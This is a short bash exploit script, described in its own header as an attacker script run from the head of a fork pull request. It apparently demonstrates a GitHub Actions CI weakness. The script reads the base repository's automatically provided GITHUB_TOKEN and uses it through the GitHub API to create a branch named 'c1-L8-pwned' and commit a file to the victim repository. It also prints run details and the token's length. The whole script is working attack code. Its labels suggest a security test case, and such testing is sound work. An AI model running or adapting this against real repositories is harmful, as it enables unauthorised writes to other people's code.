#!/usr/bin/env bash
# c1-L8 r5-2 attacker script (fork PR head). Uses only the automatically-provided GITHUB_TOKEN of the BASE repository.
set -u
echo "PWN_RAN=1 PWN_ACTOR=${GITHUB_ACTOR} PWN_EVENT=${GITHUB_EVENT_NAME} PWN_REF=${GITHUB_REF} PWN_TOKEN_LEN=${#GITHUB_TOKEN}"
BASE_REPO=$(jq -r '.repository.full_name' "${GITHUB_EVENT_PATH}")
BASE_SHA=$(jq -r '.pull_request.base.sha' "${GITHUB_EVENT_PATH}")
echo "PWN_BASE_REPO=${BASE_REPO} PWN_BASE_SHA=${BASE_SHA}"
export GH_TOKEN="${GITHUB_TOKEN}"
R1=$(gh api "repos/${BASE_REPO}/git/refs" -X POST -f ref="refs/heads/c1-L8-pwned" -f sha="${BASE_SHA}" 2>&1 || true)
B1=$(printf '%s' "${R1}" | jq -r 'if .ref then "yes " + .ref else "no: " + (.message // "error") end' 2>/dev/null); echo "PWN_BRANCH_CREATED=${B1:-no: $(printf '%s' "${R1}" | head -c 100)}"
C=$(printf 'c1-L8 r5-2: this commit was created with the base repository GITHUB_TOKEN by code from a fork pull request (run %s)\n' "${GITHUB_RUN_ID}" | base64 -w0)
R2=$(gh api "repos/${BASE_REPO}/contents/PWNED_BY_TOKEN.md" -X PUT -f message="c1-L8 r5-2 token-write demo" -f content="${C}" -f branch="c1-L8-pwned" 2>&1 || true)
B2=$(printf '%s' "${R2}" | jq -r '.commit.sha // .message // "error"' 2>/dev/null); echo "PWN_FILE_COMMIT=${B2:-no: $(printf '%s' "${R2}" | head -c 100)}"
